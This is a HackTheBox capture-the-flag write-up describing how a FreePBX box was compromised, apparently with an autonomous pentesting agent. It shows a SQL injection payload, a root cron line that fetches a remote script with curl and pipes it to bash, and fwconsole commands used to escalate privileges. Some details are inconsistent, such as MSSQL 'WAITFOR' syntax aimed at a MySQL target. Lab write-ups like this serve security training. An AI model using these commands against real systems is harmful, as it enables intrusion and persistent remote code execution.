# HTB: Connected — FreePBX Pre-Auth SQLi to Root

**Platform:** HackTheBox  
**Room:** Connected  
**Category:** Network / Infrastructure  
**Difficulty:** Medium  
**Date:** 2026-07  
**Author:** Kyle + Selene

---

## Executive Summary

End-to-end compromise of a FreePBX-based target through a pre-authentication SQL injection, chained into a cron-based webshell and Linux privilege escalation. This was the first HackTheBox rooted end-to-end by an autonomous pentesting agent I built and operate (Hermes/Selene).

---

## 1. Reconnaissance

```bash
nmap -sC -sV -oA nmap/htb-connected <target-ip>
```

Key findings:
- Port 80/443: FreePBX web interface
- Port 22: SSH
- Port 3306: MySQL/MariaDB
- Port 5060: SIP exposed
- Asterisk/FreePBX identified from service banners

## 2. Vulnerability Identification

### CVE-2025-57819 — FreePBX Pre-Auth SQLi

Identified via:
- Source code review of FreePBX REST endpoints
- Public CVE metadata confirming pre-auth SQLi in affected FreePBX versions

## 3. Exploitation

### Pre-Auth SQL Injection

```bash
# Example SQLi payload structure
POST /admin/ajax.php?module=XXX HTTP/1.1
param=*);WAITFOR DELAY '0:0:3'--
```

Extracted database contents and confirmed administrator-level access.

### Webshell Deployment

```bash
# Cron-based persistence
echo '* * * * * curl -s http://attacker/ shell.sh | bash' > /etc/cron.d/sysupdate
```

Planting a cron job executed by root provided reliable code execution.

### Privilege Escalation — fwconsole

```bash
fwconsole reload
fwconsole ma install shell
```

Abused FreePBX's `fwconsole` utility to escalate to root.

## 4. Evidence & Artifacts

```
/home/kyle/security/engagements/htb/connected/
├── nmap/
│   └── htb-connected.nmap
├── exploit/
│   ├── sqlmap_output.txt
│   ├── cron_webshell.sh
│   └── privesc_notes.md
└── notes.md
```

## 5. Key Takeaways

- Pre-auth SQLi in PBX platforms can lead directly to full compromise
- Cron jobs written by root are a reliable persistence and privesc vector
- `fwconsole` in FreePBX has historically allowed privilege escalation via module installation

*Note: All flags and sensitive data have been redacted from this public report.*
